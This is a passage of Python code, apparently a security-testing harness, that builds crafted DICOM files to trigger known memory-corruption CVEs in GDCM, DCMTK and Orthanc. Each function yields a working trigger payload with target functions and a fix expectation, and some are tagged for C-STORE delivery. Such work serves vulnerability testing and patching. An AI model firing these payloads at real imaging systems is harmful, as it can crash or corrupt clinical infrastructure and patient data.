                      'bug_class': 'lut-bounds', 'target_func': 'LookupTable::SetLUT',
                      'target_field': '(0028,1101) Palette Color LUT Descriptor'}
        ))

        return results

    @staticmethod
    def cve_2024_25569_gdcm_rawcodec_oob() -> List[AttackResult]:
        """
        CVE-2024-25569: out-of-bounds read in GDCM ``RAWCodec::DecodeBytes``
        (fixed in GDCM 3.0.24; TALOS-2024-1944).

        DecodeBytes ``memcpy``s a length derived from the image geometry
        (Rows × Columns × BitsAllocated/8 × SamplesPerPixel) without checking it
        against the actual Pixel Data (7FE0,0010) length, so an over-declared
        geometry reads past the source buffer. This is the canonical
        dimension-vs-pixeldata mismatch that the MicroDicom / Sante viewer
        memory-corruption CVEs also fall into.
        """
        EXPLICIT_LE = '1.2.840.10008.1.2.1'
        # Geometry implies 0x400 * 0x400 * 2 = 2 MiB; only 64 bytes are present.
        elems = [
            Element(0x0028, 0x0002, 'US', 1),                # SamplesPerPixel
            Element(0x0028, 0x0004, 'CS', 'MONOCHROME2'),    # PhotometricInterp
            Element(0x0028, 0x0010, 'US', 0x0400),           # Rows
            Element(0x0028, 0x0011, 'US', 0x0400),           # Columns
            Element(0x0028, 0x0100, 'US', 16),               # BitsAllocated
            Element(0x0028, 0x0101, 'US', 16),               # BitsStored
            Element(0x0028, 0x0102, 'US', 15),               # HighBit
            Element(0x0028, 0x0103, 'US', 0),                # PixelRepresentation
            Element.raw(tag=0x7FE00010, vr='OW', value=b'\x00' * 64),
        ]
        return [AttackResult(
            name='cve_2024_25569_01_raw_geometry_exceeds_pixeldata',
            category='cve',
            payload=CVEAttacks._image_part10(CVEAttacks._ds_bytes(elems), EXPLICIT_LE),
            description='Rows×Columns×BitsAllocated imply 2 MiB but Pixel Data is '
                        '64 bytes (RAW decode reads past the buffer)',
            expected_behavior='RAWCodec must bound the copy by the Pixel Data '
                              'length, not the declared geometry',
            metadata={'cve': 'CVE-2024-25569', 'library': 'GDCM',
                      'bug_class': 'length-mismatch',
                      'target_func': 'RAWCodec::DecodeBytes',
                      'target_field': '(7FE0,0010) Pixel Data vs (0028,0010/0011)',
                      'related_cve': 'CVE-2024-22100, CVE-2025-35975, CVE-2025-36521'}
        )]

    @staticmethod
    def cve_2025_48429_gdcm_rle_numsegments() -> List[AttackResult]:
        """
        CVE-2025-48429: out-of-bounds read in GDCM ``RLECodec::DecodeByStreams``
        (GDCM 3.0.24; TALOS-2025-2214).

        The RLE header is a fixed 64-byte structure: a 32-bit Number-Of-Segments
        followed by 15 32-bit segment offsets (``Offset[15]``). DecodeByStreams
        loops over the declared segment count and indexes ``Offset[]`` — a count
        greater than 15 indexes past the fixed array. We declare 16+ segments.
        """
        RLE_LOSSLESS = '1.2.840.10008.1.2.5'
        results = []

        for n_segments in (16, 0xFFFF):
            # RLE header: NumberOfSegments + 15 offset slots (PS3.5 Annex G).
            header = struct.pack('<I', n_segments)
            header += b''.join(struct.pack('<I', 64 + i * 8) for i in range(15))
            rle_body = header + b'\x00\x80' * 32  # token + literal run filler
            epd = EncapsulatedPixelData(transfer_syntax=RLE_LOSSLESS)
            epd.clear_offset_table()
            epd.add_fragment(rle_body)
            pixel_elem = Element.raw(tag=0x7FE00010, vr='OB',
                                     value=epd.encode(), length=0xFFFFFFFF)
            elems = [
                Element(0x0028, 0x0002, 'US', 1),
                Element(0x0028, 0x0004, 'CS', 'MONOCHROME2'),
                Element(0x0028, 0x0010, 'US', 8),
                Element(0x0028, 0x0011, 'US', 8),
                Element(0x0028, 0x0100, 'US', 8),
                Element(0x0028, 0x0101, 'US', 8),
                Element(0x0028, 0x0102, 'US', 7),
                Element(0x0028, 0x0103, 'US', 0),
                pixel_elem,
            ]
            results.append(AttackResult(
                name=f'cve_2025_48429_{n_segments:#06x}_rle_numsegments',
                category='cve',
                payload=CVEAttacks._image_part10(CVEAttacks._ds_bytes(elems),
                                                 RLE_LOSSLESS),
                description=f'RLE header declares {n_segments} segments; only 15 '
                            'offset slots exist',
                expected_behavior='RLE decoder must reject NumberOfSegments > 15',
                metadata={'cve': 'CVE-2025-48429', 'library': 'GDCM',
                          'delivery_hint': 'cstore',
                          'transfer_syntax': RLE_LOSSLESS,
                          'bug_class': 'oob-read',
                          'target_func': 'RLECodec::DecodeByStreams',
                          'target_field': 'RLE header NumberOfSegments'}
            ))

        return results

    @staticmethod
    def cve_2024_22373_gdcm_jpeg2000_oob() -> List[AttackResult]:
        """
        CVE-2024-22373: out-of-bounds write in GDCM
        ``JPEG2000Codec::DecodeByStreamsCommon`` (GDCM 3.0.23; fixed 3.0.24;
        TALOS-2024-1935).

        The decoder trusts the JPEG 2000 codestream's own SIZ dimensions over
        the DICOM header's Rows/Columns. A codestream whose SIZ Xsiz/Ysiz exceed
        the header geometry decodes more samples than the header-sized buffer
        holds → OOB write.
        """
        JPEG2000 = '1.2.840.10008.1.2.4.90'  # JPEG 2000 Image Compression (Lossless)

        # Minimal J2K codestream: SOC + SIZ marker with oversized Xsiz/Ysiz.
        soc = b'\xFF\x4F'
        # SIZ (FF51): Lsiz, Rsiz, Xsiz, Ysiz, XOsiz, YOsiz, XTsiz, YTsiz,
        # XTOsiz, YTOsiz, Csiz, then one component (Ssiz, XRsiz, YRsiz).
        siz_body = struct.pack('>H', 0)            # Rsiz
        siz_body += struct.pack('>I', 0x00010000)  # Xsiz = 65536 (>> header 16)
        siz_body += struct.pack('>I', 0x00010000)  # Ysiz = 65536
        siz_body += struct.pack('>IIII', 0, 0, 0x00010000, 0x00010000)  # offsets/tiles
        siz_body += struct.pack('>II', 0, 0)       # XTOsiz, YTOsiz
        siz_body += struct.pack('>H', 1)           # Csiz = 1 component
        siz_body += bytes([7, 1, 1])               # Ssiz(8-bit), XRsiz, YRsiz
        siz = b'\xFF\x51' + struct.pack('>H', len(siz_body) + 2) + siz_body
        codestream = soc + siz + b'\xFF\xD9'       # ... EOC

        epd = EncapsulatedPixelData(transfer_syntax=JPEG2000)
        epd.clear_offset_table()
        epd.add_fragment(codestream)
        pixel_elem = Element.raw(tag=0x7FE00010, vr='OB',
                                 value=epd.encode(), length=0xFFFFFFFF)
        elems = [
            Element(0x0028, 0x0002, 'US', 1),
            Element(0x0028, 0x0004, 'CS', 'MONOCHROME2'),
            Element(0x0028, 0x0010, 'US', 16),   # header Rows  = 16
            Element(0x0028, 0x0011, 'US', 16),   # header Cols  = 16
            Element(0x0028, 0x0100, 'US', 8),
            Element(0x0028, 0x0101, 'US', 8),
            Element(0x0028, 0x0102, 'US', 7),
            Element(0x0028, 0x0103, 'US', 0),
            pixel_elem,
        ]
        return [AttackResult(
            name='cve_2024_22373_01_jpeg2000_siz_exceeds_header',
            category='cve',
            payload=CVEAttacks._image_part10(CVEAttacks._ds_bytes(elems), JPEG2000),
            description='JPEG 2000 SIZ declares 65536×65536; DICOM header is '
                        '16×16 (decode overruns the header-sized buffer)',
            expected_behavior='Decoder must reconcile SIZ dimensions with the '
                              'DICOM Rows/Columns before allocating',
            metadata={'cve': 'CVE-2024-22373', 'library': 'GDCM',
                      'delivery_hint': 'cstore',
                      'transfer_syntax': JPEG2000,
                      'bug_class': 'oob-write',
                      'target_func': 'JPEG2000Codec::DecodeByStreamsCommon',
                      'target_field': 'JPEG2000 SIZ Xsiz/Ysiz vs (0028,0010/0011)'}
        )]

    @staticmethod
    def cve_2025_52582_gdcm_overlay_oob() -> List[AttackResult]:
        """
        CVE-2025-52582: out-of-bounds read in GDCM
        ``Overlay::GrabOverlayFromPixelData`` (GDCM 3.0.24; TALOS-2025-2211).

        When an overlay is embedded in the high bits of Pixel Data, GDCM walks
        ``end = array + ovlength * 8`` from Overlay Rows/Columns (60xx,0010/0011)
        without checking that ``ovlength`` fits the actual pixel buffer, so an
        over-declared overlay geometry reads past the allocation.
        """
        EXPLICIT_LE = '1.2.840.10008.1.2.1'
        elems = [
            Element(0x0028, 0x0002, 'US', 1),
            Element(0x0028, 0x0004, 'CS', 'MONOCHROME2'),
            Element(0x0028, 0x0010, 'US', 8),                # Rows
            Element(0x0028, 0x0011, 'US', 8),                # Columns
            Element(0x0028, 0x0100, 'US', 16),               # BitsAllocated
            Element(0x0028, 0x0101, 'US', 12),               # BitsStored
            Element(0x0028, 0x0102, 'US', 11),               # HighBit
            Element(0x0028, 0x0103, 'US', 0),
            # Overlay group: dims far larger than the 8×8 pixel buffer.
            Element(0x6000, 0x0010, 'US', 0x4000),           # Overlay Rows
            Element(0x6000, 0x0011, 'US', 0x4000),           # Overlay Columns
            Element(0x6000, 0x0040, 'CS', 'G'),              # Overlay Type
            Element(0x6000, 0x0100, 'US', 1),                # Overlay Bits Allocated
            Element(0x6000, 0x0102, 'US', 12),               # Overlay Bit Position
            Element.raw(tag=0x7FE00010, vr='OW', value=b'\x00' * 128),
        ]
        return [AttackResult(
            name='cve_2025_52582_01_overlay_dims_exceed_pixeldata',
            category='cve',
            payload=CVEAttacks._image_part10(CVEAttacks._ds_bytes(elems), EXPLICIT_LE),
            description='Overlay-in-pixel-data declares 16384×16384 over a 128-'
                        'byte Pixel Data buffer',
            expected_behavior='Overlay extraction must bound by the actual Pixel '
                              'Data length',
            metadata={'cve': 'CVE-2025-52582', 'library': 'GDCM',
                      'bug_class': 'oob-read',
                      'target_func': 'Overlay::GrabOverlayFromPixelData',
                      'target_field': '(6000,0010/0011) Overlay Rows/Columns'}
        )]

    @staticmethod
    def cve_2025_11266_gdcm_encapsulated_fragment_underflow() -> List[AttackResult]:
        """
        CVE-2025-11266 (CISA ICSMA-25-345-01 / CERT/CC VU#591834.1, GDCM commit
        ``5829c95c8ac3afa9a3a3413675e948959c28a789``): unsigned integer
        underflow in ``gdcm::SequenceOfFragments::ReadValue``
        (``gdcmSequenceOfFragments.h`` line 237, GDCM <= 3.0.24; fixed 3.2.2).

        When reading encapsulated ``(7FE0,0010)`` fragments, if a fragment item
        throws in ``Fragment::Read`` because its tag is not ``(FFFE,E000)`` or
        ``(FFFE,E0DD)``, the ``catch (Exception&)`` LEICA/WSI recovery branch
        checks ``(frag.GetTag().GetGroup() & 0x00ff) == 0x00e0 &&
        (frag.GetTag().GetElement() & 0xff00) == 0x0000`` and strips 3 bytes
        from the preceding fragment via ``bv->GetLength() - 3`` without checking
        ``bv->GetLength() >= 3``. A preceding 2-byte fragment (``VL = 2``)
        underflows ``2 - 3`` to ``0xFFFFFFFF``, indexing ``a[0xFFFFFFFF]`` and
        calling ``SetByteValue(bv->GetPointer(), 0xFFFFFFFF)``.
        """
        JPEG_BASELINE = '1.2.840.10008.1.2.4.50'
        # Empty Basic Offset Table (FFFE,E000) len=0 + 2-byte fragment (FFFE,E000)
        # len=2 ('\xff\xd8') + malformed fragment tag (00E0,0001) len=4 that
        # triggers the LEICA/WSI #3 catch branch on the preceding 2-byte fragment,
        # closed by Sequence Delimitation Item (FFFE,E0DD) len=0.
        encap = (
            struct.pack('<HHI', 0xFFFE, 0xE000, 0)
            + struct.pack('<HHI', 0xFFFE, 0xE000, 2) + b'\xFF\xD8'
            + struct.pack('<HHI', 0x00E0, 0x0001, 4) + b'\xFE\xFF\x00\xE0'
            + struct.pack('<HHI', 0xFFFE, 0xE0DD, 0)
        )
        pixel_elem = Element.raw(tag=0x7FE00010, vr='OB',
                                 value=encap, length=0xFFFFFFFF)
        elems = [
            Element(0x0028, 0x0002, 'US', 1),
            Element(0x0028, 0x0004, 'CS', 'MONOCHROME2'),
            Element(0x0028, 0x0010, 'US', 64),
            Element(0x0028, 0x0011, 'US', 64),
            Element(0x0028, 0x0100, 'US', 8),
            Element(0x0028, 0x0101, 'US', 8),
            Element(0x0028, 0x0102, 'US', 7),
            Element(0x0028, 0x0103, 'US', 0),
            pixel_elem,
        ]
        return [AttackResult(
            name='cve_2025_11266_01_bot_offset_underflow',
            category='cve',
            payload=CVEAttacks._image_part10(CVEAttacks._ds_bytes(elems), JPEG_BASELINE),
            description='Encapsulated Pixel Data with a 2-byte fragment followed '
                        'by tag (00E0,0001), underflowing bv->GetLength() - 3 '
                        '(2 - 3 = 0xFFFFFFFF) in SequenceOfFragments::ReadValue',
            expected_behavior='SequenceOfFragments::ReadValue must verify '
                              'bv->GetLength() >= 3 before subtracting 3',
            metadata={'cve': 'CVE-2025-11266', 'library': 'GDCM',
                      'advisory': 'ICSMA-25-345-01',
                      'bug_class': 'integer-underflow',
                      'target_func': 'gdcm::SequenceOfFragments::ReadValue',
                      'target_field': 'encapsulated Pixel Data fragment length < 3 + (00E0,00xx) tag'}
        )]

    @staticmethod
    def cve_2015_8396_gdcm_imageregionreader_int_overflow() -> List[AttackResult]:
        """
        CVE-2015-8396: integer overflow in GDCM
        ``ImageRegionReader::ReadIntoBuffer`` (fixed in GDCM 2.6.2).

        The buffer size is computed from the image geometry; geometry whose
        product overflows 32-bit arithmetic yields an undersized allocation that
        is then overrun. Set Rows × Columns × SamplesPerPixel × BitsAllocated/8
        to wrap past 2^32.
        """
        EXPLICIT_LE = '1.2.840.10008.1.2.1'
        elems = [
            Element(0x0028, 0x0002, 'US', 3),                # SamplesPerPixel = 3
            Element(0x0028, 0x0004, 'CS', 'RGB'),
            Element(0x0028, 0x0010, 'US', 0xFFFF),           # Rows
            Element(0x0028, 0x0011, 'US', 0xFFFF),           # Columns
            Element(0x0028, 0x0100, 'US', 16),               # BitsAllocated
            Element(0x0028, 0x0101, 'US', 16),
            Element(0x0028, 0x0102, 'US', 15),
            Element(0x0028, 0x0103, 'US', 0),
            Element.raw(tag=0x7FE00010, vr='OW', value=b'\x00' * 64),
        ]
        return [AttackResult(
            name='cve_2015_8396_01_geometry_size_overflow',
            category='cve',
            payload=CVEAttacks._image_part10(CVEAttacks._ds_bytes(elems), EXPLICIT_LE),
            description='65535×65535×3×2 byte geometry overflows 32-bit size '
                        'arithmetic',
            expected_behavior='Buffer sizing must use overflow-checked arithmetic',
            metadata={'cve': 'CVE-2015-8396', 'library': 'GDCM',
                      'bug_class': 'integer-overflow',
                      'target_func': 'ImageRegionReader::ReadIntoBuffer',
                      'target_field': '(0028,0010/0011) Rows/Columns'}
        )]

    # -------------------------------------------------------------------------
    # CVE-2024-28130: DCMTK type confusion in dcmpstat softcopy VOI LUT
    # -------------------------------------------------------------------------

    @staticmethod
    def cve_2024_28130_dcmtk_voi_lut_type_confusion() -> List[AttackResult]:
        """
        CVE-2024-28130: incorrect type conversion in DCMTK
        ``DVPSSoftcopyVOI_PList::createFromImage`` (dcmpstat, 3.6.8;
        TALOS-2024-1957).

        The code unconditionally casts the VOI LUT Sequence (0028,3010) element
        to ``DcmSequenceOfItems*``. A file that encodes (0028,3010) with a
        non-sequence VR (e.g. a byte string) makes the cast operate on the wrong
        object type → memory corruption / potential RCE. Faithful trigger:
        emit (0028,3010) as ``LO``/``UN`` rather than ``SQ``.
        """
        EXPLICIT_LE = '1.2.840.10008.1.2.1'
        results = []

        for vr, name, blob in (
            (b'LO', 'lo_string', b'NOT_A_SEQUENCE_OBJECT'),
            (b'UN', 'un_bytes', b'\x00' * 16),
        ):
            elems = [
                Element(0x0028, 0x0002, 'US', 1),
                Element(0x0028, 0x0004, 'CS', 'MONOCHROME2'),
                Element(0x0028, 0x0010, 'US', 4),
                Element(0x0028, 0x0011, 'US', 4),
                Element(0x0028, 0x0100, 'US', 16),
                Element(0x0028, 0x0101, 'US', 16),
                Element(0x0028, 0x0102, 'US', 15),
                Element(0x0028, 0x0103, 'US', 0),
                # VOI LUT Sequence as a non-SQ VR — the type-confusion trigger.
                Element.raw(tag=0x00283010, vr=vr, value=blob),
                Element.raw(tag=0x7FE00010, vr='OW', value=b'\x00' * 32),
            ]
            results.append(AttackResult(
                name=f'cve_2024_28130_{name}_voi_lut_not_sequence',
                category='cve',
                payload=CVEAttacks._image_part10(CVEAttacks._ds_bytes(elems),
                                                 EXPLICIT_LE),
                description=f'VOI LUT Sequence (0028,3010) encoded as {vr.decode()} '
                            'instead of SQ',
                expected_behavior='dcmpstat must type-check (0028,3010) before '
                                  'casting to a sequence',
                metadata={'cve': 'CVE-2024-28130', 'product': 'DCMTK',
                          'delivery_hint': 'cstore',
                          'transfer_syntax': EXPLICIT_LE,
                          'bug_class': 'type-confusion',
                          'target_func': 'DVPSSoftcopyVOI_PList::createFromImage',
                          'target_field': '(0028,3010) VOI LUT Sequence'}
            ))

        # DCMTK 3.6.6 DVPSSoftcopyVOI_PList::read (dcmpstat/libsrc/dvpssvl.cc:75)
        # performs the same unchecked (DcmSequenceOfItems *)stack.top() cast on
        # Softcopy VOI LUT Sequence (0028,3110).
        softcopy_elems = [
            Element(0x0028, 0x0002, 'US', 1),
            Element(0x0028, 0x0004, 'CS', 'MONOCHROME2'),
            Element(0x0028, 0x0010, 'US', 4),
            Element(0x0028, 0x0011, 'US', 4),
            Element(0x0028, 0x0100, 'US', 16),
            Element(0x0028, 0x0101, 'US', 16),
            Element(0x0028, 0x0102, 'US', 15),
            Element(0x0028, 0x0103, 'US', 0),
            Element.raw(tag=0x00283110, vr=b'LO', value=b'NOT_A_SEQUENCE_OBJECT'),
            Element.raw(tag=0x7FE00010, vr='OW', value=b'\x00' * 32),
        ]
        results.append(AttackResult(
            name='cve_2024_28130_softcopy_voi_lut_not_sequence',
            category='cve',
            payload=CVEAttacks._image_part10(CVEAttacks._ds_bytes(softcopy_elems),
                                             EXPLICIT_LE),
            description='Softcopy VOI LUT Sequence (0028,3110) encoded as LO '
                        'instead of SQ (DVPSSoftcopyVOI_PList::read cast)',
            expected_behavior='dcmpstat must type-check (0028,3110) before '
                              'casting to DcmSequenceOfItems*',
            metadata={'cve': 'CVE-2024-28130', 'product': 'DCMTK',
                      'delivery_hint': 'cstore',
                      'transfer_syntax': EXPLICIT_LE,
                      'bug_class': 'type-confusion',
                      'target_func': 'DVPSSoftcopyVOI_PList::read',
                      'target_field': '(0028,3110) Softcopy VOI LUT Sequence'}
        ))

        # DCMTK 3.6.6 DVPSSoftcopyVOI_PList::createFromImage (dvpssvl.cc:243-255)
        # also casts inner VOI LUT Sequence item elements (0028,3002) LUT
        # Descriptor and (0028,3006) LUT Data via *((DcmUnsignedShort *)(stack.top()))
        # and (0028,3004) LUT Explanation via *((DcmLongString *)(stack.top())).
        inner_item_body = CVEAttacks._ds_bytes([
            Element.raw(tag=0x00283002, vr=b'LO', value=b'WRONG_VR_DESC___'),
            Element.raw(tag=0x00283004, vr=b'US', value=b'\x41\x41'),
            Element.raw(tag=0x00283006, vr=b'LO', value=b'WRONG_VR_DATA___'),
        ])
        sq_item = (struct.pack('<HHI', 0xFFFE, 0xE000, len(inner_item_body))
                   + inner_item_body)
        inner_elems = [
            Element(0x0028, 0x0002, 'US', 1),
            Element(0x0028, 0x0004, 'CS', 'MONOCHROME2'),
            Element(0x0028, 0x0010, 'US', 4),
            Element(0x0028, 0x0011, 'US', 4),
            Element(0x0028, 0x0100, 'US', 16),
            Element(0x0028, 0x0101, 'US', 16),
            Element(0x0028, 0x0102, 'US', 15),
            Element(0x0028, 0x0103, 'US', 0),
            Element.raw(tag=0x00283010, vr=b'SQ', value=sq_item,
                        length=len(sq_item)),
            Element.raw(tag=0x7FE00010, vr='OW', value=b'\x00' * 32),
        ]
        results.append(AttackResult(
            name='cve_2024_28130_voi_lut_item_descriptor_wrong_vr',
            category='cve',
            payload=CVEAttacks._image_part10(CVEAttacks._ds_bytes(inner_elems),
                                             EXPLICIT_LE),
            description='VOI LUT Sequence (0028,3010) item encodes LUT '
                        'Descriptor (0028,3002) and LUT Data (0028,3006) as LO '
                        'and LUT Explanation (0028,3004) as US',
            expected_behavior='dcmpstat must verify element VR before '
                              'copy-assigning DcmUnsignedShort / DcmLongString',
            metadata={'cve': 'CVE-2024-28130', 'product': 'DCMTK',
                      'delivery_hint': 'cstore',
                      'transfer_syntax': EXPLICIT_LE,
                      'bug_class': 'type-confusion',
                      'target_func': 'DVPSSoftcopyVOI_PList::createFromImage',
                      'target_field': '(0028,3002)/(0028,3004)/(0028,3006) inside (0028,3010)'}
        ))

        return results

    # -------------------------------------------------------------------------
    # CVE-2026-5441..5445: Orthanc image-decoder batch (CERT/CC VU#536588)
    # -------------------------------------------------------------------------

    @staticmethod
    def cve_2026_5441_5445_orthanc_image_decoder() -> List[AttackResult]:
        """
        Orthanc ``DicomImageDecoder`` batch, CERT/CC VU#536588, fixed in 1.12.11.

        The crafted-DICOM members of the CVE-2026-5437..5445 batch that live in
        Orthanc's image pipeline (the meta-header OOB CVE-2026-5437 is handled
        by :meth:`cve_2026_5437_meta_header_oob`; the gzip/zip/Content-Length
        DoS members 5438/5439/5440 are HTTP-layer and out of scope for a DICOM
        payload):

          * CVE-2026-5441 — ``DecodePsmctRle1`` (Philips PMSCT_RLE1) OOB read
          * CVE-2026-5442 — frame-size integer overflow when dimensions arrive
            as ``UL`` instead of ``US`` → heap overflow
          * CVE-2026-5443 — PALETTE COLOR width×height 32-bit multiply overflow
          * CVE-2026-5444 — embedded PAM image dimension arithmetic overflow
          * CVE-2026-5445 — ``DecodeLookupTable`` palette index past LUT size
        """
        EXPLICIT_LE = '1.2.840.10008.1.2.1'
        results = []

        # CVE-2026-5442: Rows/Columns delivered with VR UL (4-byte) instead of
        # the expected US (2-byte). In Orthanc <= 1.12.10, DicomImageInformation
        # parsed Rows/Columns via ParseFirstUnsignedInteger without capping at
        # 65535 (the US maximum); 65536 × 65537 × 2 bytes overflows 32-bit
        # frame-size / pitch arithmetic.
        elems = [
            Element(0x0028, 0x0002, 'US', 1),
            Element(0x0028, 0x0004, 'CS', 'MONOCHROME2'),
            Element.raw(tag=0x00280010, vr='UL', value=struct.pack('<I', 0x00010000)),  # Rows = 65536 as UL
            Element.raw(tag=0x00280011, vr='UL', value=struct.pack('<I', 0x00010001)),  # Columns = 65537 as UL
            Element(0x0028, 0x0100, 'US', 16),
            Element(0x0028, 0x0101, 'US', 16),
            Element(0x0028, 0x0102, 'US', 15),
            Element(0x0028, 0x0103, 'US', 0),
            Element.raw(tag=0x7FE00010, vr='OW', value=b'\x00' * 64),
        ]
        results.append(AttackResult(
            name='cve_2026_5442_01_dimensions_as_ul',
            category='cve',
            payload=CVEAttacks._image_part10(CVEAttacks._ds_bytes(elems), EXPLICIT_LE),
            description='Rows/Columns encoded as UL (65536×65537 > US max 65535), '
                        'overflowing 32-bit frame-size arithmetic',
            expected_behavior='Decoder must reject Rows/Columns > 65535 and '
                              'bound frame-size arithmetic in 64-bit',
            metadata={'cve': 'CVE-2026-5442', 'product': 'Orthanc',
                      'cve_batch': 'CVE-2026-5437..5445', 'bug_class': 'integer-overflow',
                      'target_func': 'Orthanc::DicomImageInformation::GetFrameSize',
                      'target_field': '(0028,0010/0011) Rows/Columns VR UL'}
        ))

        # CVE-2026-5443: PALETTE COLOR in DecodeLookupTable where
        # pixelLength != target->GetWidth() * target->GetHeight() used 32-bit
        # unsigned multiplication in Orthanc <= 1.12.10. With paletteSize = 8
        # matching the 8-entry (16-byte) Red/Green/Blue LUT Data (so rc ==
        # paletteSize == 8 passes) and UL dimensions 65536×65537 (32-bit
        # product wraps to 65536), or 16-bit PALETTE COLOR where 2 * width *
        # height wraps 32-bit unsigned arithmetic.
        desc = struct.pack('<HHH', 8, 0, 8)
        elems = [
            Element(0x0028, 0x0002, 'US', 1),
            Element(0x0028, 0x0004, 'CS', 'PALETTE COLOR'),
            Element.raw(tag=0x00280010, vr='UL', value=struct.pack('<I', 0x00010000)),  # Rows = 65536
            Element.raw(tag=0x00280011, vr='UL', value=struct.pack('<I', 0x00010000)),  # Cols = 65536 (product wraps to 0)
            Element(0x0028, 0x0100, 'US', 8),
            Element(0x0028, 0x0101, 'US', 8),
            Element(0x0028, 0x0102, 'US', 7),
            Element(0x0028, 0x0103, 'US', 0),
            Element(0x0028, 0x1101, 'US', desc),
            Element(0x0028, 0x1102, 'US', desc),
            Element(0x0028, 0x1103, 'US', desc),
            Element.raw(tag=0x00281201, vr='OW', value=b'\x00' * 16),
            Element.raw(tag=0x00281202, vr='OW', value=b'\x00' * 16),
            Element.raw(tag=0x00281203, vr='OW', value=b'\x00' * 16),
            Element.raw(tag=0x7FE00010, vr='OW', value=b'\x00' * 64),
        ]
        results.append(AttackResult(
            name='cve_2026_5443_01_palette_color_dim_overflow',
            category='cve',
            payload=CVEAttacks._image_part10(CVEAttacks._ds_bytes(elems), EXPLICIT_LE),
            description='PALETTE COLOR with consistent 8-entry LUT and 65536×65536 '
                        'dimensions whose 32-bit width*height product wraps to 0 '
                        'in DecodeLookupTable',
            expected_behavior='DecodeLookupTable must compute expectedSize in '
                              'uint64_t and validate dimensions',
            metadata={'cve': 'CVE-2026-5443', 'product': 'Orthanc',
                      'cve_batch': 'CVE-2026-5437..5445', 'bug_class': 'integer-overflow',
                      'target_func': 'Orthanc::DecodeLookupTable',
                      'target_field': '(0028,0010/0011) PALETTE COLOR dimensions'}
        ))

        # CVE-2026-5445: PALETTE COLOR pixel indices larger than the LUT size —
        # a small LUT (16 entries) with pixel values up to 255 indexes past the
        # table in DecodeLookupTable.
        desc16 = struct.pack('<HHH', 16, 0, 8)
        elems = [
            Element(0x0028, 0x0002, 'US', 1),
            Element(0x0028, 0x0004, 'CS', 'PALETTE COLOR'),
            Element(0x0028, 0x0010, 'US', 4),
            Element(0x0028, 0x0011, 'US', 4),
            Element(0x0028, 0x0100, 'US', 8),
            Element(0x0028, 0x0101, 'US', 8),
            Element(0x0028, 0x0102, 'US', 7),
            Element(0x0028, 0x0103, 'US', 0),
            Element(0x0028, 0x1101, 'US', desc16),
            Element(0x0028, 0x1102, 'US', desc16),
            Element(0x0028, 0x1103, 'US', desc16),
            Element.raw(tag=0x00281201, vr='OW', value=b'\x00' * 32),
            Element.raw(tag=0x00281202, vr='OW', value=b'\x00' * 32),
            Element.raw(tag=0x00281203, vr='OW', value=b'\x00' * 32),
            # Pixel values 0xFF index well past a 16-entry LUT (4x4 = 16 bytes
            # in OB so pixelLength == width * height == 16).
            Element.raw(tag=0x7FE00010, vr='OB', value=b'\xFF' * 16),
        ]
        results.append(AttackResult(
            name='cve_2026_5445_01_palette_index_past_lut',
            category='cve',
            payload=CVEAttacks._image_part10(CVEAttacks._ds_bytes(elems), EXPLICIT_LE),
            description='PALETTE COLOR pixel indices (0xFF) exceed the 16-entry '
                        'palette LUT',
            expected_behavior='DecodeLookupTable must clamp/validate indices '
                              'against the LUT length',
            metadata={'cve': 'CVE-2026-5445', 'product': 'Orthanc',
                      'cve_batch': 'CVE-2026-5437..5445', 'bug_class': 'oob-read',
                      'target_func': 'DicomImageDecoder::DecodeLookupTable',
                      'target_field': '(7FE0,0010) palette index vs LUT size'}
        ))

        # CVE-2026-5444: embedded PAM (Netpbm) image in PamReader::ParseContent.
        # LookupIntegerParameter parses WIDTH/HEIGHT via boost::lexical_cast<int>
        # (so values > INT_MAX throw bad_lexical_cast). With WIDTH=65536,
        # HEIGHT=32768, DEPTH=1, MAXVAL=65535 (bytesPerChannel=2), both parse as
        # positive ints, pitch = 65536*1*2 = 131072, and 32-bit unsigned
        # pitch * height = 131072 * 32768 wraps to 0 — passing
        # content_.size() == header.size() + headerDelimiter.size() + 0 with an
        # empty body and then byte-swapping 4 GiB out of bounds!
        pam = (b'P7\n'
               b'WIDTH 65536\n'
               b'HEIGHT 32768\n'
               b'DEPTH 1\n'
               b'MAXVAL 65535\n'
               b'TUPLTYPE GRAYSCALE\n'
               b'ENDHDR\n')
        epd = EncapsulatedPixelData(transfer_syntax='1.2.840.10008.1.2.4.50')
        epd.clear_offset_table()
        epd.add_fragment(pam)
        pixel_elem = Element.raw(tag=0x7FE00010, vr='OB',
                                 value=epd.encode(), length=0xFFFFFFFF)
        elems = [
            Element(0x0028, 0x0002, 'US', 1),
            Element(0x0028, 0x0004, 'CS', 'MONOCHROME2'),
            Element(0x0028, 0x0010, 'US', 4),
            Element(0x0028, 0x0011, 'US', 4),
            Element(0x0028, 0x0100, 'US', 16),
            Element(0x0028, 0x0101, 'US', 16),
            Element(0x0028, 0x0102, 'US', 15),
            Element(0x0028, 0x0103, 'US', 0),
            pixel_elem,
        ]
        results.append(AttackResult(
            name='cve_2026_5444_01_embedded_pam_dim_overflow',
            category='cve',
            payload=CVEAttacks._image_part10(CVEAttacks._ds_bytes(elems),
                                             '1.2.840.10008.1.2.4.50'),
            description='Embedded PAM image with WIDTH=65536, HEIGHT=32768, '
                        'MAXVAL=65535 (bytesPerChannel=2) where 32-bit '
                        'pitch*height wraps to 0 and overruns 4 GiB in byte-swap',
            expected_behavior='PamReader::ParseContent must bound WIDTH/HEIGHT '
                              'to 65535 and compute pitch*height in uint64_t',
            metadata={'cve': 'CVE-2026-5444', 'product': 'Orthanc',
                      'cve_batch': 'CVE-2026-5437..5445',
                      'delivery_hint': 'cstore',
                      'transfer_syntax': '1.2.840.10008.1.2.4.50',
                      'bug_class': 'integer-overflow',
                      'target_func': 'Orthanc::PamReader::ParseContent',
                      'target_field': 'embedded PAM WIDTH/HEIGHT'}
        ))

        # CVE-2026-5441: Philips PMSCT_RLE1 decompression in DecodePsmctRle1.
        # ImageSource::Setup only calls DecodePsmctRle1 in the else-if branch
        # when (7FE0,0010) PixelData is ABSENT, and DecodePsmctRle1 reads the
        # compressed stream from private tag (07A1,100A) when (07A1,1011) is
        # "PMSCT_RLE1". Placing a truncated 0xA5 RLE escape / 0x5A delta escape
        # at the end of (07A1,100A) causes inbuffer[i+1]/inbuffer[i+2] to read
        # past the end of the heap buffer.
        rle_escape = b'\x01\x02\x5a\x34\x12' * 4 + b'\xa5\xff'  # ends mid-escape (i+2 == length)
        elems = [
            Element(0x0028, 0x0002, 'US', 1),
            Element(0x0028, 0x0004, 'CS', 'MONOCHROME2'),
            Element(0x0028, 0x0010, 'US', 8),
            Element(0x0028, 0x0011, 'US', 8),
